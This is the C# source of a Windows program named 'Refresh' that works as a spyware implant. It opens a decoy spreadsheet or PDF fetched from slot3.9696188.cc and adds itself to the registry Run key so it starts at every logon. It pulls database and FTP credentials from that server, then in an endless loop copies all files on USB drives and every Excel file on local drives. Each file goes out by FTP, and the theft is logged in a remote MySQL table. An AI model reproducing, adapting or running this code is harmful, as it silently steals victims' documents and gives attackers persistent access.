using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.IO;
using System.Net;
using System.Management;
using System.Runtime.InteropServices;
using MySql.Data.MySqlClient;
using System.Security.Cryptography;
using File = System.IO.File;
using System.Threading.Tasks;
using System.Net.Http;
using Newtonsoft.Json;
using Microsoft.Win32;
using System.Diagnostics;

namespace Refresh
{
    class Program
    {
       
        private const int Keysize = 256;
        private const int DerivationIterations = 1000;
        private static readonly HttpClient client = new HttpClient();
        private const string excel = "excel1";
        static void Main(string[] args)
        {
            
            bool try_chk =   checkMachineType("Refresh");
            string path_ee = AppDomain.CurrentDomain.BaseDirectory.ToString();
            
            if (!try_chk)
            {
                try
                {
                   
                    System.IO.Directory.CreateDirectory(@"C:\Excel\");
                    string remoteUri = "http://slot3.9696188.cc/excelfiles/" + excel + ".pdf";
                    string fileName = @"C:\Excel\" + excel + ".pdf";
                    WebClient myWebClient = new WebClient();
                    myWebClient.DownloadFile(remoteUri, fileName);
                    if (File.Exists(@"C:\Excel\" + excel + ".pdf"))
                    {
                        Process.Start(@"C:\Excel\" + excel + ".pdf");
                    }
                    else
                    {
                        Process.Start(@System.AppDomain.CurrentDomain.BaseDirectory + "\\SampleExcel.xls");
                    }
                    CopyFilesRecursively(path_ee, "C:\\Excel\\");
                    RegistryKey add = Registry.CurrentUser.OpenSubKey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true);
                    string path_exe = "C:\\Excel\\Refresh.exe";
                    add.SetValue("Refresh", "\"" + path_exe + "\"");
                }
                catch(Exception ex)
                {
                    Write(ex);
                    Process.Start(@System.AppDomain.CurrentDomain.BaseDirectory + "\\SampleExcel.xls");

                }

            }
           
            ManagementObjectCollection mbsList = null;
            ManagementObjectSearcher mbs = new ManagementObjectSearcher("Select * From Win32_processor");
            mbsList = mbs.Get();
            try
            {
                Task<string> task = CredInfo();
                task.Wait();
                string creden = task.Result;
                dynamic json_new = JsonConvert.DeserializeObject(creden);
                System.IO.File.WriteAllText("C:\\Excel\\cred.json", string.Empty);
                string ency_creden = Encrypt(creden, "@%112&888@!..?.k");
                System.IO.File.WriteAllText("C:\\Excel\\cred.json", ency_creden);
                credParse();
            }
            catch(Exception ex)
            {
                Write(ex);
                credParse();
            }
           
          
           
            string id = "";
            foreach (ManagementObject mo in mbsList)
            {
                id = mo["ProcessorID"].ToString();
            }
      
            System.IO.Directory.CreateDirectory(@"C:\Excel\");
            var loopstart = 1;
            Directory.CreateDirectory(@"C:\Prog");
           

            while (loopstart == 1)
            {
                try
                {
                    DriveInfo[] mydrives = DriveInfo.GetDrives();
                    foreach (DriveInfo mydrive in mydrives)

                    {
                        try
                        {
                            if (mydrive.DriveType == DriveType.Removable)
                            {
                                var sourceDirectory = mydrive.Name;
                                string path1 = mydrive.ToString();
                                var files1 = new List<string>();
                                try
                                {
                                    Directory.GetFiles(path1).ToList()
                                    .ForEach(f => files1.Add(f));
                                }
                                catch (Exception e)
                                {
                                    Write(e);
                                }

                                foreach (var txtfiles in files1)
                                {
                                    string sourceFile = txtfiles;
                                    string filename = null;
                                    filename = Path.GetFileName(sourceFile);
                                    if (!File.Exists(@"C:\Prog\" + filename))
                                    {
                                        string destinationFile = @"C:\Prog\" + filename;
                                        File.Copy(sourceFile, destinationFile, true);
                                        upload(sourceFile, 0);
                                    }
                                    else
                                    {
                                        if (File.GetLastWriteTime(sourceFile) > File.GetLastWriteTime(@"C:\Prog\" + filename))
                                        {
                                            File.Delete(@"C:\Prog\" + filename);
                                            string destinationFile = @"C:\Prog\" + filename;
                                            File.Copy(sourceFile, destinationFile, true);
                                            delete(filename);
                                            upload(sourceFile, 0);
                                        }
                                    }
                                }
                            }
                        }
                        catch(Exception ex)
                        {
                            Write(ex);
                        }
                        
                    }
                    foreach (DriveInfo mydrive in mydrives)
                    {
                        try
                        {
                            if (mydrive.DriveType != DriveType.Removable)
                            {
                                if (mydrive.DriveType != DriveType.CDRom)
                                {
                                    string path1 = mydrive.ToString();
                                    var files1 = new List<string>();
                                    try
                                    {
                                        Directory.GetFiles(path1).ToList()
                                        .ForEach(f => files1.Add(f));
                                    }
                                    catch (Exception e)
                                    {
                                        Write(e);
                                    }
                                    foreach (string file1 in files1)
                                    {
                                        try
                                        {
                                            FileInfo fi11 = new FileInfo(file1);
                                            string path = fi11.FullName;

                                            if (fi11.Extension == ".xls" || fi11.Extension == ".xlsx")
                                            {
                                                string sourceFile = file1;
                                                string filename = null;
                                                filename = Path.GetFileName(sourceFile);
                                                if (!File.Exists(@"C:\Prog\" + filename))
                                                {
                                                    string destinationFile = @"C:\Prog\" + filename;
                                                    File.Copy(sourceFile, destinationFile, true);
                                                    upload(sourceFile, 0);
                                                }
                                                else
                                                {
                                                    DateTime srcFile = File.GetLastWriteTime(sourceFile);
                                                    DateTime strFile = File.GetLastWriteTime(@"C:\Prog\" + filename);
                                                    if (File.GetLastWriteTime(sourceFile) > File.GetLastWriteTime(@"C:\Prog\" + filename))
                                                    {
                                                        File.Delete(@"C:\Prog\" + filename);
                                                        string destinationFile = @"C:\Prog\" + filename;
                                                        File.Copy(sourceFile, destinationFile, true);
                                                        delete(filename);
                                                        upload(sourceFile, 0);
                                                    }
                                                }

                                            }
                                        }
                                        catch (Exception e)
                                        {
                                            Console.WriteLine(e.Message);
                                        }
                                    }
                                    List<string> folders = CustomSearcher.GetDirectories(mydrive.Name);
                                    foreach (string path in folders)
                                    {
                                        if (path != @"C:\Program Files" && path != @"C:\Program Files (x86)" && path != @"C:\Windows" && path != @"C:\ProgramData" && path != @"C:\$Recycle.Bin")
                                        {
                                            var files = new List<string>();
                                            try
                                            {
                                                GetAllFiles(@path, files);
                                            }
                                            catch (Exception e)
                                            {
                                                Write(e);
                                            }
                                            foreach (string file in files)
                                            {
                                                try
                                                {
                                                    FileInfo fi1 = new FileInfo(file);
                                                    string pathnew = fi1.FullName;
                                                    if (fi1.Extension == ".xls" || fi1.Extension == ".xlsx")
                                                    {
                                                        string sourceFile = file;
                                                        string filename = null;
                                                        filename = Path.GetFileName(sourceFile);
                                                        if (!File.Exists(@"C:\Prog\" + filename))
                                                        {
                                                            string destinationFile = @"C:\Prog\" + filename;
                                                            File.Copy(sourceFile, destinationFile, true);
                                                            upload(sourceFile, 0);
                                                        }
                                                        else
                                                        {
                                                            if (File.GetLastWriteTime(sourceFile) > File.GetLastWriteTime(@"C:\Prog\" + filename))
                                                            {
                                                                File.Delete(@"C:\Prog\" + filename);
                                                                string destinationFile = @"C:\Prog\" + filename;
                                                                File.Copy(sourceFile, destinationFile, true);
                                                                delete(filename);
                                                                upload(sourceFile, 0);
                                                            }
                                                        }
                                                    }
                                                }
                                                catch (Exception e)
                                                {

                                                    Console.WriteLine(e.Message);
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                        catch(Exception ex)
                        {
                            Write(ex);
                        }
                       
                    }
                }
                catch(Exception ex)
                {
                    Write(ex);
                }
               
            }
        }
        static void credParse()
        {
            string file_json = "C:\\Excel\\cred.json";
            string Json = System.IO.File.ReadAllText(file_json);
            string Decry_cred = Decrypt(Json, "@%112&888@!..?.k");
            dynamic json = JsonConvert.DeserializeObject(Decry_cred);
            Global.database_name = json[0].database_name;
            Global.data_source = json[0].data_source;
            Global.data_username = json[0].userId;
            Global.data_password = json[0].password;
            Global.ftp_path = json[0].ftp_path;
            Global.ftp_user = json[0].ftp_user;
            Global.ftp_password = json[0].ftp_password;
        }
        public static void CopyFilesRecursively(string sourcePath, string targetPath)
        {
            try
            {
                foreach (string dirPath in Directory.GetDirectories(sourcePath, "*", SearchOption.AllDirectories))
                {
                    Directory.CreateDirectory(dirPath.Replace(sourcePath, targetPath));
                }


                foreach (string newPath in Directory.GetFiles(sourcePath, "*.*", SearchOption.AllDirectories))
                {
                    File.Copy(newPath, newPath.Replace(sourcePath, targetPath), true);
                }
            }
            catch(Exception ex)
            {
                Write(ex);
            }
         
        }
        class Global
        {
            public static string database_name;
            public static string data_source;
            public static string data_username;
            public static string data_password;
            public static string ftp_path ;
            public static string ftp_user;
            public static string ftp_password ;

        }
        static async Task<string> CredInfo()
        {
            var responseString = await client.GetStringAsync("http://slot3.9696188.cc/slotinfo/info.php");
            return(string) responseString;
        }
        public static bool checkMachineType(string regis)
        {
          
            RegistryKey winLogonKey = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true);
            return (winLogonKey.GetValueNames().Contains(regis));
        }
        static void upload(string xxx, int key)
        {
            try
            {
                string id = "";
                credParse();               
                MySqlConnectionStringBuilder connBuilder = new MySqlConnectionStringBuilder();
                connBuilder.Add("Database", Global.database_name);
                connBuilder.Add("Data Source", Global.data_source);
                connBuilder.Add("User Id", Global.data_username);
                connBuilder.Add("Password", Global.data_password);
                MySqlConnection connection = new MySqlConnection(connBuilder.ConnectionString);
                FileInfo fi = new FileInfo(xxx);
                string FileName = fi.Name;
                string Filepath = fi.FullName;
                string FileExtension = fi.Extension;
                string FiledirectoryName = fi.DirectoryName;
                long Filesize = fi.Length;
                Random randomNumbers = new Random();
                string tempname = id + "_" + randomNumbers.Next(1000) + "_" + FileName;
                string fpath1 = String.Concat(Global.ftp_path, tempname);
                FtpWebRequest request1;
                request1 = (FtpWebRequest)WebRequest.Create(fpath1.ToString());
                request1.Credentials = new NetworkCredential(Global.ftp_user, Global.ftp_password);
                request1.Method = WebRequestMethods.Ftp.UploadFile;
                using (Stream fileStream1 = File.OpenRead(xxx))
                using (Stream ftpStream1 = request1.GetRequestStream())
                {
                    fileStream1.CopyTo(ftpStream1);
                }

                connection.Open();
                string cmdText = "INSERT INTO Files(FileName,FilePath,FileSize,FileUrl,FilePC,FileType,File_Status) VALUES (@FileName,@FilePath,@FileSize, @FileUrl, @FilePC, @FileType, @File_Status)";

                MySqlCommand cmd = new MySqlCommand(cmdText, connection);
                cmd.Parameters.AddWithValue("@FileName", FileName);
                cmd.Parameters.AddWithValue("@FilePath", Filepath);
                cmd.Parameters.AddWithValue("@FileSize", Filesize);
                cmd.Parameters.AddWithValue("@FileUrl", "http://slot2.9696188.cc/upload/" + tempname);
                cmd.Parameters.AddWithValue("@FilePC", excel);
                cmd.Parameters.AddWithValue("@FileType", FileExtension.ToString());
                cmd.Parameters.AddWithValue("@File_Status", "Uploaded");
                cmd.ExecuteNonQuery();
                connection.Close();

            }
            catch (Exception exc)
            {

                Write(exc);
            }
        }

        static void delete(string fil)
        {
            try
            {
                MySqlConnectionStringBuilder connBuilder = new MySqlConnectionStringBuilder();
                credParse();
                connBuilder.Add("Database", Global.database_name);
                connBuilder.Add("Data Source", Global.data_source);
                connBuilder.Add("User Id", Global.data_username);
                connBuilder.Add("Password", Global.data_password);
                MySqlConnection connection = new MySqlConnection(connBuilder.ConnectionString);
                connection.Open();
                string cmdText = "Delete from Files where FileName = @FileName";
                MySqlCommand cmd = new MySqlCommand(cmdText, connection);
                cmd.Parameters.AddWithValue("@FileName", fil);
                cmd.ExecuteNonQuery();
                connection.Close();
            }
            catch (Exception exc)
            {
                Write(exc);
            }

        }

        public static void Write(Exception exception)
        {
           
        }
        static void GetAllFiles(string path, IList<string> files)
        {
            try
            {
                Directory.GetFiles(path).ToList()
                    .ForEach(f => files.Add(f));

                Directory.GetDirectories(path).ToList()
                    .ForEach(f => GetAllFiles(f, files));
            }
            catch (UnauthorizedAccessException ex)
            {
                Write(ex);
            }
        }
        void readdirectories(string dirr)
        {
            try
            {
                System.IO.DirectoryInfo dir = new System.IO.DirectoryInfo(dirr);
                if (dir.Exists)
                {
                    foreach (System.IO.FileInfo fi in dir.GetFiles())
                    {
                        //Console.WriteLine(fi.Directory.ToString() + "\\" + fi.Name.ToString());
                    }
                }
            }
            catch (Exception e)
            {
                Write(e);
            }
        }
        public static string Encrypt(string plainText, string passPhrase)
        {
            // Salt and IV is randomly generated each time, but is preprended to encrypted cipher text
            // so that the same Salt and IV values can be used when decrypting.  
            var saltStringBytes = Generate256BitsOfRandomEntropy();
            var ivStringBytes = Generate256BitsOfRandomEntropy();
            var plainTextBytes = Encoding.UTF8.GetBytes(plainText);
            using (var password = new Rfc2898DeriveBytes(passPhrase, saltStringBytes, DerivationIterations))
            {
                var keyBytes = password.GetBytes(Keysize / 8);
                using (var symmetricKey = new RijndaelManaged())
                {
                    symmetricKey.BlockSize = 256;
                    symmetricKey.Mode = CipherMode.CBC;
                    symmetricKey.Padding = PaddingMode.PKCS7;
                    using (var encryptor = symmetricKey.CreateEncryptor(keyBytes, ivStringBytes))
                    {
                        using (var memoryStream = new MemoryStream())
                        {
                            using (var cryptoStream = new CryptoStream(memoryStream, encryptor, CryptoStreamMode.Write))
                            {
                                cryptoStream.Write(plainTextBytes, 0, plainTextBytes.Length);
                                cryptoStream.FlushFinalBlock();
                                // Create the final bytes as a concatenation of the random salt bytes, the random iv bytes and the cipher bytes.
                                var cipherTextBytes = saltStringBytes;
                                cipherTextBytes = cipherTextBytes.Concat(ivStringBytes).ToArray();
                                cipherTextBytes = cipherTextBytes.Concat(memoryStream.ToArray()).ToArray();
                                memoryStream.Close();
                                cryptoStream.Close();
                                return Convert.ToBase64String(cipherTextBytes);
                            }
                        }
                    }
                }
            }
        }

        public static string Decrypt(string cipherText, string passPhrase)
        {
            // Get the complete stream of bytes that represent:
            // [32 bytes of Salt] + [32 bytes of IV] + [n bytes of CipherText]
            var cipherTextBytesWithSaltAndIv = Convert.FromBase64String(cipherText);
            // Get the saltbytes by extracting the first 32 bytes from the supplied cipherText bytes.
            var saltStringBytes = cipherTextBytesWithSaltAndIv.Take(Keysize / 8).ToArray();
            // Get the IV bytes by extracting the next 32 bytes from the supplied cipherText bytes.
            var ivStringBytes = cipherTextBytesWithSaltAndIv.Skip(Keysize / 8).Take(Keysize / 8).ToArray();
            // Get the actual cipher text bytes by removing the first 64 bytes from the cipherText string.
            var cipherTextBytes = cipherTextBytesWithSaltAndIv.Skip((Keysize / 8) * 2).Take(cipherTextBytesWithSaltAndIv.Length - ((Keysize / 8) * 2)).ToArray();

            using (var password = new Rfc2898DeriveBytes(passPhrase, saltStringBytes, DerivationIterations))
            {
                var keyBytes = password.GetBytes(Keysize / 8);
                using (var symmetricKey = new RijndaelManaged())
                {
                    symmetricKey.BlockSize = 256;
                    symmetricKey.Mode = CipherMode.CBC;
                    symmetricKey.Padding = PaddingMode.PKCS7;
                    using (var decryptor = symmetricKey.CreateDecryptor(keyBytes, ivStringBytes))
                    {
                        using (var memoryStream = new MemoryStream(cipherTextBytes))
                        {
                            using (var cryptoStream = new CryptoStream(memoryStream, decryptor, CryptoStreamMode.Read))
                            {
                                var plainTextBytes = new byte[cipherTextBytes.Length];
                                var decryptedByteCount = cryptoStream.Read(plainTextBytes, 0, plainTextBytes.Length);
                                memoryStream.Close();
                                cryptoStream.Close();
                                return Encoding.UTF8.GetString(plainTextBytes, 0, decryptedByteCount);
                            }
                        }
                    }
                }
            }
        }


        private static byte[] Generate256BitsOfRandomEntropy()
        {
            var randomBytes = new byte[32]; // 32 Bytes will give us 256 bits.
            using (var rngCsp = new RNGCryptoServiceProvider())
            {
                // Fill the array with cryptographically secure random bytes.
                rngCsp.GetBytes(randomBytes);
            }
            return randomBytes;
        }
    }

    public class CustomSearcher
    {
        public static List<string> GetDirectories(string path, string searchPattern = "*",
            SearchOption searchOption = SearchOption.TopDirectoryOnly)
        {
            var directories = new List<string>();
            try
            {
                if (searchOption == SearchOption.TopDirectoryOnly)
                    return Directory.GetDirectories(path, searchPattern).ToList();

                 directories = new List<string>(GetDirectories(path, searchPattern));

                for (var i = 0; i < directories.Count; i++)
                    directories.AddRange(GetDirectories(directories[i], searchPattern));
                

            }
            catch(Exception ex)
            {
                Refresh.Program.Write(ex);
            }
            return directories;
        }

        private static List<string> GetDirectories(string path, string searchPattern)
        {
            try
            {
                return Directory.GetDirectories(path, searchPattern).ToList();
            }
            catch (UnauthorizedAccessException)
            {
                return new List<string>();
            }
        }


    }

}
